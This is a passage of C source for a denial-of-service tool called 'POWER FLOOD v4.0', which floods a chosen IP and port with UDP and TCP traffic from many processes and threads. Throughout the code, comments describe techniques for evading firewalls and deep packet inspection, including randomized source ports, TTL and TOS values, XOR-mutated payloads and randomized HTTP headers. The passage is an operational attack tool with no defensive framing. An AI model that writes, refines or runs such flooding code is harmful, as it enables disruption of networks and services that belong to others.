        tcp_total_payloads++;
    }
}

/* ==================== CPU AFFINITY ==================== */
static void bind_core(int core_id) {
    cpu_set_t cpuset;
    CPU_ZERO(&cpuset);
    CPU_SET(core_id % sysconf(_SC_NPROCESSORS_ONLN), &cpuset);
    pthread_setaffinity_np(pthread_self(), sizeof(cpu_set_t), &cpuset);
}

/* ==================== MAKE SOCKET NONBLOCKING ==================== */
static inline void set_nonblocking(int fd) {
    int flags = fcntl(fd, F_GETFL, 0);
    if (flags >= 0) fcntl(fd, F_SETFL, flags | O_NONBLOCK);
}

/* ==================== UDP SOCKET SETUP WITH FIREWALL BYPASS ==================== */
/*
 * Firewall bypass techniques (standard SOCK_DGRAM, no root needed):
 *   1. Random source port binding  — defeat stateful per-port tracking
 *   2. IP_TTL randomization        — confuse TTL-based rate limiters
 *   3. IP_TOS/DSCP rotation        — bypass QoS-based filtering
 *   4. IP_MTU_DISCOVER=DONT       — allow any packet size, disable PMTU
 *   5. Payload XOR mutation        — defeat DPI/signature filters
 *   6. Port=0 → random dest port  — scatter across port space
 */
static int udp_make_sock(const char *ip, int port, int sock_idx) {
    int s = socket(AF_INET, SOCK_DGRAM, 0);
    if (s < 0) return -1;

    int reuse = 1;
    setsockopt(s, SOL_SOCKET, SO_REUSEADDR, &reuse, sizeof(reuse));
    setsockopt(s, SOL_SOCKET, SO_REUSEPORT, &reuse, sizeof(reuse));

    int sndbuf = SNDBUF_SIZE;
    setsockopt(s, SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));

    /* Bypass technique 1: bind to random source port */
    struct sockaddr_in src;
    memset(&src, 0, sizeof(src));
    src.sin_family = AF_INET;
    /* Mix thread index + time for port diversity: 1024..65535 */
    uint16_t sport = (uint16_t)(1024 + ((sock_idx * 7919 + (int)(time(NULL) & 0xFFFF)) % 64511));
    src.sin_port = htons(sport);
    src.sin_addr.s_addr = INADDR_ANY;
    bind(s, (struct sockaddr *)&src, sizeof(src)); /* ignore error — kernel picks if taken */

    /* Bypass technique 2: randomize TTL (32..128) */
    int ttl = 32 + (sock_idx * 13 % 96);
    setsockopt(s, IPPROTO_IP, IP_TTL, &ttl, sizeof(ttl));

    /* Bypass technique 3: rotate TOS/DSCP field */
    static const int tos_vals[] = {0x00, 0x10, 0x28, 0x48, 0x68, 0xB8, 0xE0, 0x04};
    int tos = tos_vals[sock_idx % 8];
    setsockopt(s, IPPROTO_IP, IP_TOS, &tos, sizeof(tos));

    /* Bypass technique 4: disable PMTU discovery — allow any packet size */
    int pmtu = IP_PMTUDISC_DONT;
    setsockopt(s, IPPROTO_IP, IP_MTU_DISCOVER, &pmtu, sizeof(pmtu));

    /* Connect to target */
    struct sockaddr_in dst;
    memset(&dst, 0, sizeof(dst));
    dst.sin_family = AF_INET;
    /* Bypass technique 6: port=0 → random dest port scatter */
    int dport = (port == 0) ? (1 + (sock_idx * 31337 % 65534)) : port;
    dst.sin_port = htons(dport);
    inet_pton(AF_INET, ip, &dst.sin_addr);
    connect(s, (struct sockaddr *)&dst, sizeof(dst));

    return s;
}

/* Bypass technique 5: XOR-mutate a payload segment to defeat DPI */
static inline void mutate_payload(char *buf, int len, uint64_t key) {
    int i = 0;
    for (; i + 8 <= len; i += 8)
        *(uint64_t *)(buf + i) ^= key;
    for (; i < len; i++)
        buf[i] ^= (uint8_t)(key >> (8 * (i & 7)));
}

/* HTTP header field randomizer — modifies specific fields while keeping request valid */
static inline void mutate_http_headers(char *buf, int len) {
    if (len < 20) return;
    /* Find X-Request-ID or randomize a numeric field */
    char *xreq = memmem(buf, len, "X-Request-ID: ", 14);
    if (xreq && len - (int)(xreq - buf) > 50) {
        /* Replace hex values in X-Request-ID */
        char *hex = xreq + 14;
        for (int i = 0; i < 36 && hex[i] != '\r'; i++) {
            if (hex[i] != '-' && hex[i] != '\r' && hex[i] != '\n') {
                static const char hexchars[] = "0123456789abcdef";
                hex[i] = hexchars[fast_rand() % 16];
            }
        }
    }
    /* Randomize If-None-Match ETag */
    char *etag = memmem(buf, len, "If-None-Match: \"", 16);
    if (etag && len - (int)(etag - buf) > 30) {
        char *val = etag + 16;
        for (int i = 0; i < 16 && val[i] != '"'; i++) {
            static const char hexchars[] = "0123456789abcdef";
            val[i] = hexchars[fast_rand() % 16];
        }
    }
}

/* ==================== GSO FLOOD (UDP_SEGMENT) ==================== */
static void __attribute__((hot, optimize("O3"))) flood_gso(config_t *cfg, int thread_id) {
    int socks[SOCKETS_PER_THREAD];

    for (int s = 0; s < SOCKETS_PER_THREAD; s++) {
        socks[s] = udp_make_sock(cfg->ip_target, cfg->port, thread_id * SOCKETS_PER_THREAD + s);
        if (socks[s] < 0) socks[s] = (s > 0) ? socks[0] : socket(AF_INET, SOCK_DGRAM, 0);
    }

    /* Build GSO buffer — fill with payload data */
    int seg_size = cfg->packet_size;
    if (seg_size > GSO_SEGMENT_SIZE) seg_size = GSO_SEGMENT_SIZE;
    int total_size = GSO_BATCH_SIZE;

    char *gso_buffer;
    if (posix_memalign((void **)&gso_buffer, 4096, total_size) != 0) return;

    /* Fill buffer with repeating payload data */
    int offset = 0;
    while (offset < total_size) {
        int idx = next_payload_idx();
        int len = payload_lens[idx];
        if (len > seg_size) len = seg_size;
        if (offset + len > total_size) len = total_size - offset;
        memcpy(gso_buffer + offset, payloads[idx], len);
        /* Pad to segment boundary */
        int padded = seg_size;
        if (offset + padded > total_size) padded = total_size - offset;
        if (padded > len) memset(gso_buffer + offset + len, 0, padded - len);
        offset += padded;
    }

    /* Setup cmsg for UDP_SEGMENT */
    char control[CMSG_SPACE(sizeof(uint16_t))];
    struct iovec iov;
    iov.iov_base = gso_buffer;
    iov.iov_len = total_size;

    struct msghdr msg;
    memset(&msg, 0, sizeof(msg));
    msg.msg_iov = &iov;
    msg.msg_iovlen = 1;
    msg.msg_control = control;
    msg.msg_controllen = sizeof(control);

    struct cmsghdr *cm = CMSG_FIRSTHDR(&msg);
    cm->cmsg_level = SOL_UDP;
    cm->cmsg_type = UDP_SEGMENT;
    cm->cmsg_len = CMSG_LEN(sizeof(uint16_t));
    *((uint16_t *)CMSG_DATA(cm)) = seg_size;

    uint64_t end_ns = fast_monotonic_ns() + (uint64_t)cfg->duration * 1000000000ULL;

    int sock_idx = 0;
    int loop_count = 0;

    while (1) {
        if (__builtin_expect(++loop_count >= TIME_CHECK_INTERVAL, 0)) {
            loop_count = 0;
            if (fast_monotonic_ns() >= end_ns) break;

            /* Periodically refresh GSO buffer with new payload data */
            offset = 0;
            while (offset < total_size) {
                int idx = next_payload_idx();
                int len = payload_lens[idx];
                if (len > seg_size) len = seg_size;
                if (offset + len > total_size) len = total_size - offset;
                memcpy(gso_buffer + offset, payloads[idx], len);
                int padded = seg_size;
                if (offset + padded > total_size) padded = total_size - offset;
                offset += padded;
            }
        }

        /* Bypass: mutate buffer header bytes to defeat DPI signatures */
        uint64_t mkey = fast_rand();
        mutate_payload(gso_buffer, seg_size < 32 ? seg_size : 32, mkey);

        int cur_sock = socks[sock_idx & (SOCKETS_PER_THREAD - 1)];
        sock_idx++;

        sendmsg(cur_sock, &msg, MSG_DONTWAIT);
    }

    free(gso_buffer);
    for (int s = 0; s < SOCKETS_PER_THREAD; s++) close(socks[s]);
}

/* ==================== SENDMMSG FLOOD (FALLBACK) ==================== */
static void __attribute__((hot, optimize("O3"))) flood_sendmmsg(config_t *cfg, int thread_id) {
    int socks[SOCKETS_PER_THREAD];

    for (int s = 0; s < SOCKETS_PER_THREAD; s++) {
        socks[s] = udp_make_sock(cfg->ip_target, cfg->port, thread_id * SOCKETS_PER_THREAD + s);
        if (socks[s] < 0) socks[s] = (s > 0) ? socks[0] : socket(AF_INET, SOCK_DGRAM, 0);
    }

    int burst = cfg->burst_size;
    if (burst > MAX_BURST) burst = MAX_BURST;

    struct iovec iov[MAX_BURST];
    struct mmsghdr msgs[MAX_BURST];

    /* Pre-build structures — zero-copy pointer swap */
    memset(msgs, 0, sizeof(struct mmsghdr) * burst);
    for (int i = 0; i < burst; i++) {
        msgs[i].msg_hdr.msg_iov = &iov[i];
        msgs[i].msg_hdr.msg_iovlen = 1;
    }

    uint64_t end_ns = fast_monotonic_ns() + (uint64_t)cfg->duration * 1000000000ULL;

    int sock_idx = 0;
    int loop_count = 0;

    while (1) {
        if (__builtin_expect(++loop_count >= TIME_CHECK_INTERVAL, 0)) {
            loop_count = 0;
            if (fast_monotonic_ns() >= end_ns) break;
        }

        /* Zero-copy payload pointer swap — no memcpy, no scratch buffer */
        /* DPI bypass handled by: GSO mutation + 30+ protocol payloads + random selection */
        for (int i = 0; i < burst; i++) {
            int idx = next_payload_idx();
            int len = payload_lens[idx];
            if (len > cfg->packet_size) len = cfg->packet_size;
            iov[i].iov_base = payloads[idx];
            iov[i].iov_len  = len;
        }

        int cur_sock = socks[sock_idx & (SOCKETS_PER_THREAD - 1)];
        sock_idx++;

        sendmmsg(cur_sock, msgs, burst, MSG_DONTWAIT);
    }

    for (int s = 0; s < SOCKETS_PER_THREAD; s++) close(socks[s]);
}

/* ==================== TCP FLOOD ENGINE — EPOLL DRIVEN ==================== */
/*
 * High-performance TCP flood:
 *   - epoll ET (edge-triggered) for O(1) event dispatch
 *   - SO_LINGER(0) → RST on close → instant port/conntrack recycle
 *   - TCP_QUICKACK → no delayed ACK delay
 *   - TCP_NODELAY → send immediately
 *   - Keeps pumping payloads on writable (EPOLLOUT) connections
 *   - 2048 concurrent connections per thread
 *   - No root required
 */

#define TCP_CONN_PER_THREAD  2048  /* concurrent connections per thread */
#define TCP_EPOLL_EVENTS     256   /* events per epoll_wait() batch */

static inline int tcp_new_conn(int epfd, const struct sockaddr_in *dst,
                               config_t *cfg) {
    int s = socket(AF_INET, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
    if (s < 0) return -1;

    /* SO_LINGER(0) = RST on close, instant recycling */
    struct linger lg = {.l_onoff = 1, .l_linger = 0};
    setsockopt(s, SOL_SOCKET, SO_LINGER, &lg, sizeof(lg));

    int one = 1;
    setsockopt(s, SOL_SOCKET,  SO_REUSEADDR,  &one, sizeof(one));
    setsockopt(s, SOL_SOCKET,  SO_REUSEPORT,  &one, sizeof(one));
    setsockopt(s, SOL_SOCKET,  SO_KEEPALIVE,  &one, sizeof(one));
    setsockopt(s, IPPROTO_TCP, TCP_NODELAY,   &one, sizeof(one));
    setsockopt(s, IPPROTO_TCP, TCP_QUICKACK,  &one, sizeof(one));

    /* Large send buffer to queue more data per connection */
    int sndbuf = 4 * 1024 * 1024;  /* 4MB — absorb bursts */
    setsockopt(s, SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));

    int r = connect(s, (struct sockaddr *)dst, sizeof(*dst));
    if (r < 0 && errno != EINPROGRESS) { close(s); return -1; }

    struct epoll_event ev;
    ev.events  = EPOLLOUT | EPOLLET | EPOLLERR | EPOLLHUP | EPOLLRDHUP | EPOLLONESHOT;
    ev.data.fd = s;
    if (epoll_ctl(epfd, EPOLL_CTL_ADD, s, &ev) < 0) { close(s); return -1; }
    return s;
}

static void __attribute__((hot, optimize("O3"))) flood_tcp(config_t *cfg, int thread_id) {
    struct sockaddr_in dst;
    memset(&dst, 0, sizeof(dst));
    dst.sin_family = AF_INET;
    dst.sin_port   = htons(cfg->port);
    inet_pton(AF_INET, cfg->ip_target, &dst.sin_addr);

    uint64_t end_ns = fast_monotonic_ns() + (uint64_t)cfg->duration * 1000000000ULL;

    int epfd = epoll_create1(EPOLL_CLOEXEC);
    if (epfd < 0) return;

    /* Track active conn count */
    int active = 0;

    /* Pre-fill connection pool */
    for (int i = 0; i < TCP_CONN_PER_THREAD; i++) {
        if (tcp_new_conn(epfd, &dst, cfg) >= 0) active++;
    }

    struct epoll_event events[TCP_EPOLL_EVENTS];

    while (1) {
        /* Check time using fast TSC-based clock */
        if (fast_monotonic_ns() >= end_ns) break;

        /* 0ms when pool empty (retry fast), 5ms when full (wait for events) */
        int timeout_ms = (active == 0) ? 0 : 5;
        int n = epoll_wait(epfd, events, TCP_EPOLL_EVENTS, timeout_ms);
        if (n < 0) { if (errno == EINTR) continue; break; }

        for (int i = 0; i < n; i++) {
            int fd = events[i].data.fd;
            uint32_t ev = events[i].events;

            if (ev & (EPOLLERR | EPOLLHUP | EPOLLRDHUP)) {
                /* Connection failed/closed — recycle */
                epoll_ctl(epfd, EPOLL_CTL_DEL, fd, NULL);
                close(fd);
                active--;
                /* Immediately open a replacement */
                if (tcp_new_conn(epfd, &dst, cfg) >= 0) active++;
                continue;
            }

            if (ev & EPOLLOUT) {
                /* Connection ready — pump payloads until kernel buf full (EAGAIN) */
                int dead = 0;
                while (!dead) {
                    int pidx = (int)fast_range((uint32_t)fast_rand(), (uint32_t)tcp_total_payloads);
                    /* Mutate headers for DPI evasion (only HTTP payloads) */
                    if (pidx < (int)NUM_HTTP_PAYLOADS)
                        mutate_http_headers(tcp_payloads[pidx], tcp_payload_lens[pidx] > 1024 ? 1024 : tcp_payload_lens[pidx]);
                    ssize_t sent = send(fd,
                                       tcp_payloads[pidx],
                                       tcp_payload_lens[pidx],
                                       MSG_DONTWAIT | MSG_NOSIGNAL);
                    if (sent < 0) {
                        if (errno == EAGAIN || errno == EWOULDBLOCK) break; /* buf full, yield */
                        /* Hard error — recycle connection */
                        epoll_ctl(epfd, EPOLL_CTL_DEL, fd, NULL);
                        close(fd);
                        active--;
                        if (tcp_new_conn(epfd, &dst, cfg) >= 0) active++;
                        dead = 1;
                    }
                }

                if (!dead) {
                    /* Re-arm EPOLLONESHOT */
                    struct epoll_event re;
                    re.events  = EPOLLOUT | EPOLLET | EPOLLERR | EPOLLHUP | EPOLLRDHUP | EPOLLONESHOT;
                    re.data.fd = fd;
                    epoll_ctl(epfd, EPOLL_CTL_MOD, fd, &re);
                }
            }
        }

        /* Refill pool — try up to 64 new conns per outer loop */
        int tries = 0;
        while (active < TCP_CONN_PER_THREAD && tries < 64) {
            if (tcp_new_conn(epfd, &dst, cfg) >= 0) active++;
            else tries++;  /* count failures, not successes */
            if (tries >= 16 && active == 0) break; /* target unreachable, slow down */
        }
    }

    close(epfd);
}

/* ==================== THREAD ENTRY ==================== */
void* flood_thread(void *arg) {
    thread_arg_t *thread = (thread_arg_t *)arg;
    config_t *cfg = thread->cfg;

    bind_core(thread->thread_id);
    seed_rng(thread->thread_id + thread->process_id * 10000);
    build_shuffle_table();

    if (thread->use_tcp) {
        /* TCP flood path */
        flood_tcp(cfg, thread->thread_id);
    } else {
        /* UDP flood path */
        if (cfg->use_gso) {
            flood_gso(cfg, thread->thread_id);
        } else {
            flood_sendmmsg(cfg, thread->thread_id);
        }
    }

    return NULL;
}

/* ==================== RUN FLOOD ==================== */
void run_flood(config_t *cfg, int process_id) {
    pthread_t tid[MAX_THREADS];
    thread_arg_t args[MAX_THREADS];

    int total_threads = cfg->threads;
    int tcp_threads = 0;
    int udp_threads = total_threads;

    if (cfg->attack_mode == MODE_TCP) {
        tcp_threads = total_threads;
        udp_threads = 0;
    } else if (cfg->attack_mode == MODE_BOTH) {
        tcp_threads = total_threads / 2;
        udp_threads = total_threads - tcp_threads;
        if (tcp_threads < 1) tcp_threads = 1;
        if (udp_threads < 1) udp_threads = 1;
    }

    for (int i = 0; i < total_threads; i++) {
        args[i].cfg = cfg;
        args[i].thread_id = i;
        args[i].process_id = process_id;
        /* First udp_threads are UDP, rest are TCP */
        args[i].use_tcp = (i >= udp_threads) ? 1 : 0;
        pthread_create(&tid[i], NULL, flood_thread, &args[i]);
    }

    for (int i = 0; i < total_threads; i++) {
        pthread_join(tid[i], NULL);
    }
}

/* ==================== GSO AVAILABILITY CHECK ==================== */
static int check_gso_support(void) {
    int sock = socket(AF_INET, SOCK_DGRAM, 0);
    if (sock < 0) return 0;

    uint16_t val = 1472;
    int ret = setsockopt(sock, SOL_UDP, UDP_SEGMENT, &val, sizeof(val));
    close(sock);
    return (ret == 0);
}

/* ==================== PARSE MODE ==================== */
static int parse_mode(const char *str) {
    if (!str) return MODE_UDP;
    if (strcasecmp(str, "udp") == 0) return MODE_UDP;
    if (strcasecmp(str, "tcp") == 0) return MODE_TCP;
    if (strcasecmp(str, "both") == 0) return MODE_BOTH;
    return MODE_UDP; /* default */
}

static const char* mode_str(int mode) {
    switch (mode) {
        case MODE_UDP:  return "UDP only";
        case MODE_TCP:  return "TCP only";
        case MODE_BOTH: return "UDP + TCP";
        default:        return "Unknown";
    }
}

/* ==================== MAIN ==================== */
int main(int argc, char *argv[]) {
    signal(SIGPIPE, SIG_IGN); /* Ignore broken pipe for TCP */

    /* Calibrate TSC for fast time checks */
    calibrate_tsc();

    /* Raise open-file limit for large connection pools */
    struct rlimit rl;
    getrlimit(RLIMIT_NOFILE, &rl);
    rl.rlim_cur = (rl.rlim_max == RLIM_INFINITY || rl.rlim_max > 1048576)
                  ? 1048576 : rl.rlim_max;
    setrlimit(RLIMIT_NOFILE, &rl);

    if (argc < 4) {
        printf("╔══════════════════════════════════════════════════╗\n");
        printf("║     POWER FLOOD v4.0 — UDP + TCP ENGINE         ║\n");
        printf("╠══════════════════════════════════════════════════╣\n");
        printf("║ Standard sockets — No root/raw socket needed    ║\n");
        printf("╚══════════════════════════════════════════════════╝\n\n");
        printf("Usage: %s <ip> <port> <duration> [mode] [pkt_size] [burst] [threads] [processes]\n\n", argv[0]);
        printf("Modes:\n");
        printf("  udp   — UDP flood only (GSO/sendmmsg) [default]\n");
        printf("  tcp   — TCP epoll flood (%d conns/thread, ET, RST recycle)\n", TCP_CONN_PER_THREAD);
        printf("  both  — UDP + TCP combined\n\n");
        printf("Features:\n");
        printf("  UDP: GSO (~44 pkts/syscall), sendmmsg batch, 30+ protocols\n");
        printf("  TCP: epoll ET, %d conns/thread, SO_LINGER(0)+TCP_QUICKACK\n", TCP_CONN_PER_THREAD);
        printf("  All: %dMB send buffers, RLIMIT_NOFILE=1M, multi-process x multi-thread\n", SNDBUF_SIZE / 1024 / 1024);
        return 1;
    }

    config_t cfg;
    memset(&cfg, 0, sizeof(cfg));
    strncpy(cfg.ip_target, argv[1], sizeof(cfg.ip_target) - 1);
    cfg.port = atoi(argv[2]);
    cfg.duration = atoi(argv[3]);
    cfg.attack_mode = (argc >= 5) ? parse_mode(argv[4]) : MODE_UDP;
    cfg.packet_size = (argc >= 6) ? atoi(argv[5]) : MAX_PACKET_SIZE;
    cfg.burst_size = (argc >= 7) ? atoi(argv[6]) : MAX_BURST;

    int nproc = sysconf(_SC_NPROCESSORS_ONLN);

    cfg.threads = (argc >= 8) ? atoi(argv[7]) : nproc;
    if (cfg.threads > MAX_THREADS) cfg.threads = MAX_THREADS;
    if (cfg.threads < 1) cfg.threads = 1;

    cfg.num_processes = (argc >= 9) ? atoi(argv[8]) : nproc;
    if (cfg.num_processes > 256) cfg.num_processes = 256;
    if (cfg.num_processes < 1) cfg.num_processes = 1;

    /* Auto-detect GSO support (only relevant for UDP mode) */
    cfg.use_gso = (cfg.attack_mode != MODE_TCP) ? check_gso_support() : 0;

    /* Compute stats */
    int tcp_threads = 0, udp_threads = cfg.threads;
    if (cfg.attack_mode == MODE_TCP) {
        tcp_threads = cfg.threads; udp_threads = 0;
    } else if (cfg.attack_mode == MODE_BOTH) {
        tcp_threads = cfg.threads / 2;
        udp_threads = cfg.threads - tcp_threads;
    }

    int total_udp_sockets = cfg.num_processes * udp_threads * SOCKETS_PER_THREAD;
    int total_tcp_conns   = cfg.num_processes * tcp_threads * TCP_CONN_PER_THREAD;
    int pkts_per_syscall = cfg.use_gso ? (GSO_BATCH_SIZE / cfg.packet_size) : cfg.burst_size;

    printf("╔══════════════════════════════════════════════════╗\n");
    printf("║      POWER FLOOD v4.0 — UDP + TCP ENGINE        ║\n");
    printf("╠══════════════════════════════════════════════════╣\n");
    printf("║ Target     : %-35s║\n", cfg.ip_target);
    printf("║ Port       : %-35d║\n", cfg.port);
    printf("║ Duration   : %-33ds ║\n", cfg.duration);
    printf("║ Mode       : %-35s║\n", mode_str(cfg.attack_mode));
    printf("║ Processes  : %-35d║\n", cfg.num_processes);
    printf("║ Threads    : %-25d(total) ║\n", cfg.threads);
    if (cfg.attack_mode == MODE_BOTH) {
        printf("║   UDP Thds : %-35d║\n", udp_threads);
        printf("║   TCP Thds : %-35d║\n", tcp_threads);
    }
    if (cfg.attack_mode != MODE_TCP) {
        printf("║ Pkt Size   : %-33dB ║\n", cfg.packet_size);
        printf("║ UDP Sockets: %-35d║\n", total_udp_sockets);
        printf("║ GSO Mode   : %-35s║\n", cfg.use_gso ? "ON (~44 pkts/syscall)" : "OFF (sendmmsg fallback)");
        printf("║ Pkts/call  : ~%-34d║\n", pkts_per_syscall);
        printf("║ Burst      : %-35d║\n", cfg.burst_size);
    }
    if (cfg.attack_mode != MODE_UDP) {
        printf("║ TCP Engine : %-35s║\n", "SOCK_STREAM non-blocking");
        printf("║ TCP Conns  : %-35d║\n", total_tcp_conns);
        printf("║ Conns/thrd : %-35d║\n", TCP_CONN_PER_THREAD);
        printf("║ TCP Method : non-blocking connect + send        ║\n");
    }
    printf("║ Sndbuf     : %-33dMB ║\n", SNDBUF_SIZE / 1024 / 1024);
    printf("╚══════════════════════════════════════════════════╝\n");

    printf("[*] Generating payloads...\n");
    generate_payloads();
    printf("[*] Loaded %d UDP payloads (30+ protocols + random)\n", total_payloads);

    if (cfg.attack_mode != MODE_UDP) {
        generate_tcp_payloads(cfg.ip_target);
        printf("[*] Loaded %d TCP payloads (HTTP + random data)\n", tcp_total_payloads);
    }

    printf("[+] LAUNCHING FLOOD — %s mode\n", mode_str(cfg.attack_mode));
    printf("[+] %d processes × %d threads = %d workers\n",
           cfg.num_processes, cfg.threads, cfg.num_processes * cfg.threads);

    for (int i = 0; i < cfg.num_processes; i++) {
        pid_t pid = fork();
        if (pid == 0) {
            run_flood(&cfg, i);
            exit(0);
        }
    }

    for (int i = 0; i < cfg.num_processes; i++) wait(NULL);

    printf("[+] Flood complete.\n");
    return 0;
}
